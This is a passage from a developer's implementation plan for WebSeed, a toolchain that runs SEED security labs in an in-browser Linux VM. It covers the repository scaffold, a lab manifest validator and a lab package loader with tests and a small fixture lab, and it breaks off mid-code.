# WebSeed Plan 1: Disk and Lab Toolchain

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Build WebSeed's disk (`seed.erofs`) inside unkernel, the lab-package toolchain, and the three pilot labs (Secret-Key Encryption, Buffer Overflow ARM64, TCP Attacks), all tested headlessly under Node, with spikes S2, S4 and S5 answered.

**Architecture:** Node only hosts unkernel through its SDK (`unkernel/node`). Everything else runs in the guest: provisioning, packing, compiling lab servers, lab setup and checks. A lab is a directory `labs/<id>/`. The toolchain validates it, compiles its servers in a build guest (`build.sh`), and turns it into a bundle mounted read-only at `/opt/seed/lab`, as the website will do in Plan 2. The VM tests boot the built disk exactly as the page will, with a file instead of a URL.

**Tech Stack:** Node ≥ 24.20 (TypeScript run by Node's type stripping, no build step), `node:test`, unkernel `0.3.0-261211-8c60aa6`, bash and Debian 13 (trixie, arm64) in the guest.

**Spec:** `docs/superpowers/specs/2026-12-17-webseed-design.md`. Read sections 1, 5, 6, 7, 9, 10 and 13 before starting any task.

**Later plans:** Plan 2 builds the website, service worker, deploy, CI and the personal-site link. Plan 3 covers the web labs and Firefox (S3). Plan 4 onwards adds the remaining labs.

## Global Constraints

- **R1. Everything runs inside unkernel.** Every program a lab uses runs in the unkernel guest: services, attack tools, compilers, the lab's web browser, setup, checks and export packaging. Host code only drives the SDK.
- **R2. Nobody installs anything.** The guest has no network at lab time, and every dependency is already on the disk. Maintainers need only Node and `npm install`.
- **R3. Lightweight.** No containers, container runner, UI framework, server, web fonts, analytics or machine snapshots. Plain processes, plus bare network namespaces where a lab needs separate network stacks.
- **R4. Fast.** Budgets in spec section 10: guest memory 512 MiB (crypto, software), 1024 MiB (network), 2048 MiB (web). At most 40 MB read before the first prompt. First prompt within 3 s warm and 15 s on a first visit. `setup.sh` within 5 s (crypto, software), 10 s (network) or 60 s (web). A typical Check within 5 s.
- **R5. Self-contained.** At lab time nothing is fetched from any host.
- unkernel is pinned exactly: `"unkernel": "0.3.0-261211-8c60aa6"`. The only other dependencies are the dev dependencies `typescript` and `@types/node`.
- TypeScript runs through Node's type stripping. Imports carry `.ts` extensions, types are imported with `import type` or `type` specifiers, and there are no enums, namespaces or constructor parameter properties.
- Guest scripts are bash (`#!/bin/bash`), and every function in `lab.sh` is idempotent.
- In bash with `set -o pipefail`, never end a pipeline with `grep -q`: an early exit can fail the pipeline. Use `grep ... >/dev/null`.
- SEED's files come from `https://github.com/seed-labs/seed-labs` at commit `8b961448e7929ff175ded62d9b557a3dcb9c9510`. Changes made for WebSeed are marked with a `WebSeed:` comment. If GCC 14 rejects SEED's C code, fix the code in the lab's files, with a `WebSeed:` comment (spec 5.4). Never add flags that hide the error.
- Lab packages are CC BY-NC-SA 4.0 (inherited from SEED). WebSeed's code is MIT.
- Student-facing text is plain Australian English, with no inflated claims. Markdown is limited to: paragraphs, `###` sub-headings, lists, fenced code blocks, inline code, bold, links and blockquotes (for "Differs from SEED"). No tables and no raw HTML. Task files hold only the task's body, and the page adds the title from `lab.json`.
- Reference solutions never go in this repository. `solutions/` is a separate private git repository, ignored here.
- Build outputs go to `out/` (git-ignored). Temporary files go to `os.tmpdir()`.
- **Sandbox and time.** These need the network: `npm install`, the first `debianImage()` call (it downloads unkernel's Debian image from GitHub releases, about 78 MB, into `out/cache/`), `curl` from `raw.githubusercontent.com`, and the disk build (the guest uses the host's network). `npm` is wrapped by safe-chain, which must write to `~/.safe-chain`, and the disk build's guest opens raw TCP connections. Run both outside the sandbox, and expect a permission prompt. The disk build takes 20 to 60 minutes and VM test files take minutes each, so run them in the background.
- Every commit message ends with the `Co-Authored-By:` line of the model that wrote it (the examples below show `Claude Opus 5.5 <noreply@anthropic.com>`).
- TypeScript is pinned to `^7.0.2`, not `^7.1.2`: 7.1.x was still inside the package manager's minimum-age window when this plan was written.

## File Structure

```
WebSeed/
├── package.json, tsconfig.json, .gitignore, README.md, LICENSE
├── src/
│   ├── paths.ts              ROOT, OUT, diskPath()
│   ├── budgets.ts            spec section 10 as constants, SLACK
│   ├── measure.ts            record() measurements to out/measurements/
│   ├── lab/
│   │   ├── manifest.ts       lab.json types + parseManifest()
│   │   ├── load.ts           loadLab(), loadLabs(): the package contract
│   │   └── bundle.ts         makeBundle(), bundleToTree(): what the guest mounts
│   └── vm/
│       ├── boot.ts           bootVm(), run(), sh(), stream(), newDataDisk(), debianImage()
│       └── lab.ts            startLab(), runSetup(), runCheck(), buildPrebuilt(), prebuiltFiles()
├── disk/
│   ├── packages.txt          Debian packages on the disk
│   ├── provision.sh          build boot 1, in the guest: apt, the seed user, helpers
│   ├── pack.sh               build boot 2, in the guest: mkfs.erofs
│   ├── build.ts              drives both boots under Node
│   └── rootfs/usr/local/
│       ├── bin/seedsh        root shell in a host's namespace (docksh)
│       ├── bin/seedhosts     hosts and addresses (dockps)
│       ├── bin/seedview      shows a BMP in the terminal (eog)
│       └── lib/seed/
│           ├── lab.sh        setup helpers: files, addresses, LANs, hosts, daemons
│           └── hostrc        seedsh's shell start-up file
├── scripts/build-labs.ts     runs every lab's build.sh into out/prebuilt/<id>/
├── labs/
│   ├── README.md             licence and provenance
│   ├── secret-key-encryption/
│   ├── buffer-overflow-arm64/
│   └── tcp-attacks/
└── test/
    ├── *.test.ts             fast host tests (npm test)
    ├── fixtures/labs/hello/  a minimal lab for toolchain tests
    └── vm/*.test.ts          VM tests (npm run test:vm)
```

---

### Task 1: Repository scaffold

**Files:**
- Create: `.gitignore`, `package.json`, `tsconfig.json`, `README.md`, `LICENSE`, `src/paths.ts`
- Test: `test/paths.test.ts`

**Interfaces:**
- Produces: `ROOT: string` (the repository root, absolute, no trailing slash), `OUT: string` (`ROOT/out`), `diskPath(): string` (`$WEBSEED_DISK`, else `OUT/disk/seed.erofs`).

- [ ] **Step 1: Initialise git and write the ignore file**

```bash
cd /Users/lyk/Documents/projects/research/online-os/WebSeed
git init -b main
```

`.gitignore`:

```
node_modules/
out/
solutions/
.DS_Store
```

- [ ] **Step 2: Write `package.json`, `tsconfig.json`, `LICENSE` and `README.md`**

`package.json`:

```json
{
  "name": "webseed",
  "private": true,
  "type": "module",
  "description": "SEED Security Labs in the browser, on unkernel",
  "license": "MIT",
  "engines": { "node": ">=24.20" },
  "scripts": {
    "test": "node --test test/*.test.ts",
    "test:vm": "node scripts/build-labs.ts && node --test --test-concurrency=1 test/vm/*.test.ts",
    "typecheck": "tsc --noEmit",
    "disk:build": "node disk/build.ts",
    "labs:build": "node scripts/build-labs.ts"
  }
}
```

`tsconfig.json`:

```json
{
  "compilerOptions": {
    "target": "es2024",
    "module": "nodenext",
    "moduleResolution": "nodenext",
    "allowImportingTsExtensions": true,
    "erasableSyntaxOnly": true,
    "verbatimModuleSyntax": true,
    "noEmit": true,
    "strict": true,
    "skipLibCheck": true,
    "types": ["node"]
  },
  "include": ["src", "test", "disk", "scripts"]
}
```

`LICENSE`: the MIT licence text with the line `Copyright (c) 2026 the WebSeed authors`.

`README.md`:

````markdown
# WebSeed

SEED Security Labs in the browser, on [unkernel](https://github.com/pithings/unkernel). Students do the labs in a Linux machine that runs inside their own browser, with nothing to install.

Design: [docs/superpowers/specs/2026-12-17-webseed-design.md](docs/superpowers/specs/2026-12-17-webseed-design.md).

## Commands

```
npm test              fast tests
npm run typecheck     TypeScript check
npm run disk:build    builds out/disk/seed.erofs inside unkernel (network, 20 to 60 minutes)
npm run labs:build    compiles the labs' servers inside unkernel into out/prebuilt/
npm run test:vm       boots the disk and tests the labs (slow)
```

WebSeed's code is MIT. The lab packages in `labs/` are adapted from SEED Labs and are CC BY-NC-SA 4.0 (see `labs/README.md`).
````

- [ ] **Step 3: Install the dependencies (outside the sandbox)**

```bash
npm install --save-exact unkernel@0.3.0-261211-8c60aa6
npm install --save-dev typescript@^7.0.2 @types/node@^26.6.12
node -e 'import("unkernel/node").then((m) => console.log(typeof m.createKernel))'
```

Expected: the last command prints `function`. `package.json` now has `"unkernel": "0.3.0-261211-8c60aa6"` under `dependencies`.

- [ ] **Step 4: Write the failing test**

`test/paths.test.ts`:

```ts
import { test } from "node:test";
import assert from "node:assert/strict";
import { existsSync } from "node:fs";
import { join } from "node:path";
import { ROOT, OUT, diskPath } from "../src/paths.ts";

test("ROOT is the repository root", () => {
  assert.ok(existsSync(join(ROOT, "package.json")));
  assert.equal(OUT, join(ROOT, "out"));
});

test("diskPath() defaults to out/disk/seed.erofs and honours WEBSEED_DISK", () => {
  const saved = process.env.WEBSEED_DISK;
  try {
    delete process.env.WEBSEED_DISK;
    assert.equal(diskPath(), join(OUT, "disk", "seed.erofs"));
    process.env.WEBSEED_DISK = "/elsewhere/seed.erofs";
    assert.equal(diskPath(), "/elsewhere/seed.erofs");
  } finally {
    if (saved === undefined) delete process.env.WEBSEED_DISK;
    else process.env.WEBSEED_DISK = saved;
  }
});
```

- [ ] **Step 5: Run it to see it fail**

Run: `npm test`
Expected: FAIL, cannot find module `../src/paths.ts`.

- [ ] **Step 6: Implement**

`src/paths.ts`:

```ts
// Where things are: the repository, build outputs and the disk image.
import { fileURLToPath } from "node:url";
import { join } from "node:path";

/** The repository's root directory. */
export const ROOT = join(fileURLToPath(new URL(".", import.meta.url)), "..");

/** Build outputs (git-ignored). */
export const OUT = join(ROOT, "out");

/** The disk the VM tests boot: $WEBSEED_DISK, else out/disk/seed.erofs. */
export function diskPath(): string {
  return process.env.WEBSEED_DISK ?? join(OUT, "disk", "seed.erofs");
}
```

- [ ] **Step 7: Run the tests and the type check**

Run: `npm test && npm run typecheck`
Expected: 2 tests pass. `tsc` prints nothing and exits 0.

- [ ] **Step 8: Commit**

```bash
git add .gitignore package.json package-lock.json tsconfig.json README.md LICENSE src/paths.ts test/paths.test.ts docs/
git commit -m "chore: scaffold WebSeed with unkernel pinned

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 2: Lab manifest

**Files:**
- Create: `src/lab/manifest.ts`
- Test: `test/manifest.test.ts`

**Interfaces:**
- Produces:
  ```ts
  type Category = "crypto" | "software" | "network" | "web";
  type Status = "faithful" | "adapted";
  interface Terminal { label: string; host?: string }
  interface Task { id: string; title: string; check: boolean }
  interface LabManifest { id; title; category: Category; status: Status; seed: string;
    vm: { memoryMiB: number; cpus: number; browser: boolean }; terminals: Terminal[]; tasks: Task[] }
  const MEMORY_BUDGET_MIB: Record<Category, number>  // 512, 512, 1024, 2048
  function parseManifest(value: unknown): LabManifest  // throws Error("lab.json:\n  <path>: <problem>\n  ...")
  ```

- [ ] **Step 1: Write the failing tests**

`test/manifest.test.ts`:

```ts
import { test } from "node:test";
import assert from "node:assert/strict";
import { parseManifest } from "../src/lab/manifest.ts";

const valid = () => ({
  id: "buffer-overflow-arm64",
  title: "Buffer Overflow Attack Lab (ARM64)",
  category: "software",
  status: "faithful",
  seed: "https://seedsecuritylabs.org/Labs_20.04/Software/Buffer_Overflow_Server_ARM64/",
  vm: { memoryMiB: 512, cpus: 2, browser: false },
  terminals: [{ label: "seed@VM" }, { label: "victim", host: "victim" }],
  tasks: [
    { id: "01", title: "Get familiar with the shellcode", check: false },
    { id: "02", title: "Level-1 attack", check: true },
  ],
});

test("a valid manifest parses unchanged", () => {
  assert.deepEqual(parseManifest(valid()), valid());
});

const cases: Array<[string, (m: any) => void, RegExp]> = [
  ["an unknown field", (m) => { m.extra = 1; }, /extra: unknown field/],
  ["a bad id", (m) => { m.id = "Buffer_Overflow"; }, /id: must be lowercase words joined by hyphens/],
  ["an empty title", (m) => { m.title = " "; }, /title: must be a non-empty string/],
  ["an unknown category", (m) => { m.category = "misc"; }, /category: must be one of crypto, software, network, web/],
  ["an unknown status", (m) => { m.status = "later"; }, /status: must be one of faithful, adapted/],
  ["a seed link elsewhere", (m) => { m.seed = "https://example.com/"; }, /seed: must be a https:\/\/seedsecuritylabs.org\/ URL/],
  ["memory over the category budget", (m) => { m.vm.memoryMiB = 1024; }, /vm.memoryMiB: must be at most 512 for software labs/],
  ["memory that is not an integer", (m) => { m.vm.memoryMiB = "512"; }, /vm.memoryMiB: must be an integer of at least 256/],
  ["an unknown vm field", (m) => { m.vm.gpu = true; }, /vm.gpu: unknown field/],
  ["too many CPUs", (m) => { m.vm.cpus = 8; }, /vm.cpus: must be an integer from 1 to 4/],
  ["a browser without 2048 MiB", (m) => { m.category = "web"; m.vm.browser = true; m.vm.memoryMiB = 1024; }, /vm.browser: needs vm.memoryMiB of at least 2048/],
  ["no terminals", (m) => { m.terminals = []; }, /terminals: must be a non-empty array/],
  ["a bad host name", (m) => { m.terminals[1].host = "Host A"; }, /terminals\[1\].host: must be a namespace name/],
  ["a host name too long for a veth", (m) => { m.terminals[1].host = "averylonghostname"; }, /terminals\[1\].host: must be a namespace name/],
  ["no tasks", (m) => { m.tasks = []; }, /tasks: must be a non-empty array/],
  ["a task id that is not two digits", (m) => { m.tasks[0].id = "1"; }, /tasks\[0\].id: must be two digits/],
  ["a duplicate task id", (m) => { m.tasks[1].id = "01"; }, /tasks\[1\].id: duplicate id 01/],
  ["a check that is not a boolean", (m) => { m.tasks[0].check = "yes"; }, /tasks\[0\].check: must be true or false/],
];

for (const [name, change, message] of cases) {
  test(`rejects ${name}`, () => {
    const m = valid();
    change(m);
    assert.throws(() => parseManifest(m), message);
  });
}

test("reports every problem at once", () => {
  const m: any = valid();
  m.id = "X";
  m.tasks = [];
  assert.throws(() => parseManifest(m), (e: Error) => /\bid:/.test(e.message) && /\btasks:/.test(e.message));
});

test("rejects a value that is not an object", () => {
  assert.throws(() => parseManifest([]), /lab.json: must be an object/);
});
```

- [ ] **Step 2: Run them to see them fail**

Run: `node --test test/manifest.test.ts`
Expected: FAIL, cannot find module `../src/lab/manifest.ts`.

- [ ] **Step 3: Implement**

`src/lab/manifest.ts`:

```ts
// The lab.json contract (spec section 6). parseManifest() checks a parsed
// lab.json and returns it typed, or throws one Error listing every problem.

export type Category = "crypto" | "software" | "network" | "web";
export type Status = "faithful" | "adapted";

export interface Terminal {
  label: string;
  /** A network namespace: the tab opens `seedsh <host>`. */
  host?: string;
}

export interface Task {
  /** Two digits: tasks/<id>-*.md and checks/<id>.sh. */
  id: string;
  title: string;
  check: boolean;
}

export interface LabManifest {
  id: string;
  title: string;
  category: Category;
  status: Status;
  /** The original lab on seedsecuritylabs.org. */
  seed: string;
  vm: { memoryMiB: number; cpus: number; browser: boolean };
  terminals: Terminal[];
  tasks: Task[];
}

/** Guest memory budget per category (spec section 10). */
export const MEMORY_BUDGET_MIB: Record<Category, number> = { crypto: 512, software: 512, network: 1024, web: 2048 };

const CATEGORIES: readonly string[] = ["crypto", "software", "network", "web"];
const STATUSES: readonly string[] = ["faithful", "adapted"];
const ID = /^[a-z0-9]+(-[a-z0-9]+)*$/;
/** The main end of a host's veth is "v-<host>", which must fit Linux's 15 characters. */
const HOST = /^[a-z][a-z0-9-]{0,11}$/;
const TASK_ID = /^[0-9]{2}$/;

function isObject(v: unknown): v is Record<string, unknown> {
  return typeof v === "object" && v !== null && !Array.isArray(v);
}

function isText(v: unknown): v is string {
  return typeof v === "string" && v.trim() !== "";
}

function isInt(v: unknown): v is number {
  return Number.isInteger(v);
}

export function parseManifest(value: unknown): LabManifest {
  if (!isObject(value)) throw new Error("lab.json: must be an object");
  const problems: string[] = [];
  const bad = (path: string, what: string) => {
    problems.push(`${path}: ${what}`);
  };
  const known = (obj: Record<string, unknown>, keys: string[], prefix: string) => {
    for (const key of Object.keys(obj)) if (!keys.includes(key)) bad(`${prefix}${key}`, "unknown field");
  };

  known(value, ["id", "title", "category", "status", "seed", "vm", "terminals", "tasks"], "");
  const { id, title, category, status, seed, vm, terminals, tasks } = value;
  if (typeof id !== "string" || !ID.test(id)) bad("id", "must be lowercase words joined by hyphens");
  if (!isText(title)) bad("title", "must be a non-empty string");
  if (typeof category !== "string" || !CATEGORIES.includes(category)) bad("category", `must be one of ${CATEGORIES.join(", ")}`);
  if (typeof status !== "string" || !STATUSES.includes(status)) bad("status", `must be one of ${STATUSES.join(", ")}`);
  if (typeof seed !== "string" || !seed.startsWith("https://seedsecuritylabs.org/")) bad("seed", "must be a https://seedsecuritylabs.org/ URL");

  if (!isObject(vm)) bad("vm", "must be an object");
  else {
    known(vm, ["memoryMiB", "cpus", "browser"], "vm.");
    const budget = MEMORY_BUDGET_MIB[category as Category];
    if (!isInt(vm.memoryMiB) || vm.memoryMiB < 256) bad("vm.memoryMiB", "must be an integer of at least 256");
    else if (budget !== undefined && vm.memoryMiB > budget) bad("vm.memoryMiB", `must be at most ${budget} for ${category} labs`);
    if (!isInt(vm.cpus) || vm.cpus < 1 || vm.cpus > 4) bad("vm.cpus", "must be an integer from 1 to 4");
    if (typeof vm.browser !== "boolean") bad("vm.browser", "must be true or false");
    else if (vm.browser && isInt(vm.memoryMiB) && vm.memoryMiB < 2048) bad("vm.browser", "needs vm.memoryMiB of at least 2048");
  }

  if (!Array.isArray(terminals) || terminals.length === 0) bad("terminals", "must be a non-empty array");
  else {
    terminals.forEach((t: unknown, i) => {
      const at = `terminals[${i}]`;
      if (!isObject(t)) return bad(at, "must be an object");
      known(t, ["label", "host"], `${at}.`);
      if (!isText(t.label)) bad(`${at}.label`, "must be a non-empty string");
      if (t.host !== undefined && (typeof t.host !== "string" || !HOST.test(t.host))) {
        bad(`${at}.host`, "must be a namespace name: a lowercase letter, then up to 11 lowercase letters, digits or hyphens");
      }
    });
  }

  if (!Array.isArray(tasks) || tasks.length === 0) bad("tasks", "must be a non-empty array");
  else {
    const seen = new Set<string>();
    tasks.forEach((t: unknown, i) => {
      const at = `tasks[${i}]`;
      if (!isObject(t)) return bad(at, "must be an object");
      known(t, ["id", "title", "check"], `${at}.`);
      if (typeof t.id !== "string" || !TASK_ID.test(t.id)) bad(`${at}.id`, "must be two digits");
      else if (seen.has(t.id)) bad(`${at}.id`, `duplicate id ${t.id}`);
      else seen.add(t.id);
      if (!isText(t.title)) bad(`${at}.title`, "must be a non-empty string");
      if (typeof t.check !== "boolean") bad(`${at}.check`, "must be true or false");
    });
  }

  if (problems.length > 0) throw new Error(`lab.json:\n  ${problems.join("\n  ")}`);
  return value as unknown as LabManifest;
}
```

- [ ] **Step 4: Run the tests and the type check**

Run: `node --test test/manifest.test.ts && npm run typecheck`
Expected: 21 tests pass, and `tsc` exits 0.

- [ ] **Step 5: Commit**

```bash
git add src/lab/manifest.ts test/manifest.test.ts
git commit -m "feat: lab.json contract and validation

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 3: Lab loader, bundle and fixture lab

**Files:**
- Create: `src/lab/load.ts`, `src/lab/bundle.ts`
- Create: the fixture lab `test/fixtures/labs/hello/`. Its files are `lab.json`, `intro.md`, `setup.sh`, `build.sh`, `service/hello.c`, `checks/01.sh`, `lib/greet.sh`, `tasks/01-say-hello.md`, `tasks/02-look-around.md`, `files/hello.txt`, `files/run.sh` and `files/blob.bin`.
- Test: `test/load.test.ts`, `test/bundle.test.ts`, `test/labs-content.test.ts`

**Interfaces:**
- Consumes: `parseManifest`, `LabManifest` (Task 2); `ROOT` (Task 1).
- Produces:
  ```ts
  // src/lab/load.ts
  interface LabFile { path: string /* relative, "/"-separated */; data: Uint8Array }
  interface Lab { dir: string; manifest: LabManifest; files: LabFile[] /* sorted by path */ }
  const LABS_DIR: string  // ROOT/labs
  function loadLab(dir: string): Promise<Lab>   // throws Error("<dir>:\n  <problem>\n  ...")
  function loadLabs(labsDir?: string): Promise<Lab[]>  // directories only, sorted; [] if labsDir is missing
  // src/lab/bundle.ts
  interface BundleFile { text?: string; base64?: string }
  interface Bundle { v: 1; id: string; files: Record<string, BundleFile> /* keys sorted */ }
  function inBundle(path: string): boolean  // lab.json, setup.sh, checks/**, lib/**, files/**
  function makeBundle(lab: Lab, prebuilt?: LabFile[]): Bundle  // prebuilt files go under "prebuilt/"
  function bundleToTree(bundle: Bundle): FsTree  // nested object for createKernel's mounts
  ```
- The package contract that `loadLab` enforces (spec section 6):
  - The top level holds only `lab.json`, `intro.md`, `setup.sh` and `build.sh`, and the directories `checks/`, `lib/`, `files/`, `service/` and `tasks/`.
  - `lab.json` is valid, and its `id` equals the directory name.
  - `intro.md` and `setup.sh` exist.
  - `setup.sh`, `build.sh`, `checks/*.sh` and `lib/*.sh` start with `#!/bin/bash\n`.
  - Every task has exactly one `tasks/<id>-<slug>.md` (slug `[a-z0-9-]+`), which does not start with `#`.
  - Every task with `check: true` has `checks/<id>.sh`.
  - Every `checks/*.sh` is `checks/<id>.sh` for a task with `check: true`.
  - Every `tasks/*` file belongs to a task.

- [ ] **Step 1: Write the fixture lab**

`test/fixtures/labs/hello/lab.json`:

```json
{
  "id": "hello",
  "title": "Hello (test fixture)",
  "category": "crypto",
  "status": "adapted",
  "seed": "https://seedsecuritylabs.org/Labs_20.04/Crypto/Crypto_Encryption/",
  "vm": { "memoryMiB": 512, "cpus": 2, "browser": false },
  "terminals": [{ "label": "seed@VM" }],
  "tasks": [
    { "id": "01", "title": "Say hello", "check": true },
    { "id": "02", "title": "Look around", "check": false }
  ]
}
```

`test/fixtures/labs/hello/intro.md`:

```markdown
A test fixture for WebSeed's lab toolchain. It is not a lab.
```

`test/fixtures/labs/hello/setup.sh`:

```bash
#!/bin/bash
# Test fixture: the student's files, a prebuilt program, an address and a daemon.
set -euo pipefail
. /usr/local/lib/seed/lab.sh
seed_lab_files
seed_install /opt/seed/lab/prebuilt/hello /opt/seed/run/hello/hello
seed_addr 10.9.0.99/24
seed_daemon hello-listener - /opt/seed/run/hello nc -lk 10.9.0.99 7777
seed_wait_tcp - 7777 10.9.0.99
```

`test/fixtures/labs/hello/build.sh`:

```bash
#!/bin/bash
# Test fixture: compiles service/hello.c into $1.
set -euo pipefail
gcc -O2 -o "$1/hello" /opt/seed/lab-src/service/hello.c
```

`test/fixtures/labs/hello/service/hello.c`:

```c
#include <stdio.h>

int main(void)
{
    puts("hello from a prebuilt program");
    return 0;
}
```

`test/fixtures/labs/hello/checks/01.sh`:

```bash
#!/bin/bash
# Passes when ~/lab/answer.txt holds the answer.
. /opt/seed/lab/lib/greet.sh
if [ "$(cat /home/seed/lab/answer.txt 2>/dev/null)" = 42 ]; then
	greet "passed"
	exit 0
fi
echo "Write the answer into ~/lab/answer.txt."
exit 1
```

`test/fixtures/labs/hello/lib/greet.sh`:

```bash
#!/bin/bash
# Shared by the fixture's checks.
greet() { echo "hello: $1"; }
```

`test/fixtures/labs/hello/tasks/01-say-hello.md`:

```markdown
Write `42` into `~/lab/answer.txt`.
```

`test/fixtures/labs/hello/tasks/02-look-around.md`:

```markdown
Look at the files in `~/lab`.
```

`test/fixtures/labs/hello/files/hello.txt` contains the single line `Hello from the fixture lab.` followed by a newline. `test/fixtures/labs/hello/files/run.sh`:

```bash
#!/bin/bash
echo run
```

Make `files/blob.bin` (the bytes 0 to 255, to test binary files):

```bash
node -e 'require("node:fs").writeFileSync("test/fixtures/labs/hello/files/blob.bin", Buffer.from(Array.from({ length: 256 }, (_, i) => i)))'
```

- [ ] **Step 2: Write the failing loader tests**

`test/load.test.ts`:

```ts
import { test } from "node:test";
import assert from "node:assert/strict";
import { cp, mkdtemp, mkdir, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { ROOT } from "../src/paths.ts";
import { loadLab, loadLabs } from "../src/lab/load.ts";

const FIXTURE = join(ROOT, "test", "fixtures", "labs", "hello");

test("loads the fixture lab with every file, sorted", async () => {
  const lab = await loadLab(FIXTURE);
  assert.equal(lab.manifest.id, "hello");
  assert.equal(lab.dir, FIXTURE);
  assert.deepEqual(lab.files.map((f) => f.path), [
    "build.sh",
    "checks/01.sh",
    "files/blob.bin",
    "files/hello.txt",
    "files/run.sh",
    "intro.md",
    "lab.json",
    "lib/greet.sh",
    "service/hello.c",
    "setup.sh",
    "tasks/01-say-hello.md",
    "tasks/02-look-around.md",
  ]);
  assert.equal(lab.files.find((f) => f.path === "files/blob.bin")?.data.length, 256);
});

/** A copy of the fixture, changed, in a directory named `name`. */
async function variant(change: (dir: string) => Promise<void>, name = "hello"): Promise<string> {
  const dir = join(await mkdtemp(join(tmpdir(), "webseed-lab-")), name);
  await cp(FIXTURE, dir, { recursive: true });
  await change(dir);
  return dir;
}

const broken: Array<[string, (dir: string) => Promise<void>, RegExp, string?]> = [
  ["no setup.sh", (d) => rm(join(d, "setup.sh")), /no setup.sh/],
  ["no intro.md", (d) => rm(join(d, "intro.md")), /no intro.md/],
  ["a script without #!/bin/bash", (d) => writeFile(join(d, "setup.sh"), "#!/bin/sh\n"), /setup.sh must start with #!\/bin\/bash/],
  ["a check for a task without check: true", (d) => writeFile(join(d, "checks", "02.sh"), "#!/bin/bash\n"), /checks\/02.sh belongs to no task with check: true/],
  ["a task with check: true but no check", (d) => rm(join(d, "checks", "01.sh")), /task 01 has check: true but no checks\/01.sh/],
  ["a task without its file", (d) => rm(join(d, "tasks", "01-say-hello.md")), /task 01 needs exactly one tasks\/01-\*\.md \(found 0\)/],
  ["a task with two files", (d) => writeFile(join(d, "tasks", "01-other.md"), "More.\n"), /task 01 needs exactly one tasks\/01-\*\.md \(found 2\)/],
  ["a task file for no task", (d) => writeFile(join(d, "tasks", "03-extra.md"), "Extra.\n"), /tasks\/03-extra.md belongs to no task/],
  ["a task file starting with a heading", (d) => writeFile(join(d, "tasks", "02-look-around.md"), "# Look\n"), /tasks\/02-look-around.md must not start with a heading/],
  ["a stray top-level file", (d) => writeFile(join(d, "notes.txt"), "x\n"), /notes.txt: not part of a lab package/],
  ["a stray top-level directory", async (d) => { await mkdir(join(d, "docs")); await writeFile(join(d, "docs", "a.md"), "x\n"); }, /docs\/a.md: not part of a lab package/],
  ["an invalid lab.json", (d) => writeFile(join(d, "lab.json"), "{}"), /lab.json:/],
  ["an id that differs from the directory", async () => {}, /id "hello" differs from the directory name/, "other"],
];

for (const [name, change, message, dirName] of broken) {
  test(`rejects ${name}`, async () => {
    const dir = await variant(change, dirName);
    await assert.rejects(loadLab(dir), message);
  });
}

test("loadLabs loads each lab directory, sorted, and ignores files", async () => {
  const root = await mkdtemp(join(tmpdir(), "webseed-labs-"));
  await cp(FIXTURE, join(root, "hello"), { recursive: true });
  await writeFile(join(root, "README.md"), "Labs.\n");
  const labs = await loadLabs(root);
  assert.deepEqual(labs.map((l) => l.manifest.id), ["hello"]);
  assert.deepEqual(await loadLabs(join(root, "missing")), []);
});
```

- [ ] **Step 3: Run them to see them fail**

Run: `node --test test/load.test.ts`
Expected: FAIL, cannot find module `../src/lab/load.ts`.

- [ ] **Step 4: Implement the loader**

`src/lab/load.ts`:

```ts
// Reads a lab package (labs/<id>/, spec section 6) and checks the contract
// beyond lab.json: the files a lab may have, its task files, checks and scripts.
import { existsSync } from "node:fs";
import { readFile, readdir } from "node:fs/promises";
import { basename, join, relative, sep } from "node:path";
import { ROOT } from "../paths.ts";
import { parseManifest, type LabManifest } from "./manifest.ts";

export interface LabFile {
  /** Relative to the lab directory, with "/" separators. */
  path: string;
  data: Uint8Array;
}

export interface Lab {
  dir: string;
  manifest: LabManifest;
  /** Every file in the lab directory, sorted by path. */
  files: LabFile[];
}

export const LABS_DIR = join(ROOT, "labs");

const TOP_FILES = new Set(["lab.json", "intro.md", "setup.sh", "build.sh"]);
const TOP_DIRS = new Set(["checks", "lib", "files", "service", "tasks"]);
const IGNORED = new Set([".DS_Store"]);

export const byPath = (a: LabFile, b: LabFile) => (a.path < b.path ? -1 : a.path > b.path ? 1 : 0);

async function walk(dir: string, base: string): Promise<LabFile[]> {
  const out: LabFile[] = [];
  for (const entry of await readdir(dir, { withFileTypes: true })) {
    if (IGNORED.has(entry.name)) continue;
    const full = join(dir, entry.name);
    if (entry.isDirectory()) out.push(...(await walk(full, base)));
    else if (entry.isFile()) out.push({ path: relative(base, full).split(sep).join("/"), data: new Uint8Array(await readFile(full)) });
    else throw new Error(`${full}: a lab holds only files and directories`);
  }
  return out;
}

const text = (f: LabFile) => new TextDecoder().decode(f.data);

export async function loadLab(dir: string): Promise<Lab> {
  const files = (await walk(dir, dir)).sort(byPath);
  const find = (path: string) => files.find((f) => f.path === path);
  const json = find("lab.json");
  if (!json) throw new Error(`${dir}:\n  no lab.json`);
  let manifest: LabManifest;
  try {
    manifest = parseManifest(JSON.parse(text(json)));
  } catch (e) {
    throw new Error(`${dir}:\n  ${(e as Error).message}`);
  }

  const problems: string[] = [];
  if (manifest.id !== basename(dir)) problems.push(`id "${manifest.id}" differs from the directory name`);
  for (const f of files) {
    const top = f.path.split("/")[0];
    if (f.path.includes("/") ? !TOP_DIRS.has(top) : !TOP_FILES.has(top)) problems.push(`${f.path}: not part of a lab package`);
  }
  if (!find("intro.md")) problems.push("no intro.md");
  if (!find("setup.sh")) problems.push("no setup.sh");
  for (const f of files) {
    if (/^(setup|build)\.sh$|^(checks|lib)\/.*\.sh$/.test(f.path) && !text(f).startsWith("#!/bin/bash\n")) {
      problems.push(`${f.path} must start with #!/bin/bash`);
    }
  }
  for (const task of manifest.tasks) {
    const md = files.filter((f) => new RegExp(`^tasks/${task.id}-[a-z0-9-]+\\.md$`).test(f.path));
    if (md.length !== 1) problems.push(`task ${task.id} needs exactly one tasks/${task.id}-*.md (found ${md.length})`);
    if (task.check && !find(`checks/${task.id}.sh`)) problems.push(`task ${task.id} has check: true but no checks/${task.id}.sh`);
  }
  for (const f of files.filter((f) => f.path.startsWith("tasks/"))) {
    const m = /^tasks\/([0-9]{2})-[a-z0-9-]+\.md$/.exec(f.path);
    if (!m || !manifest.tasks.some((t) => t.id === m[1])) problems.push(`${f.path} belongs to no task`);
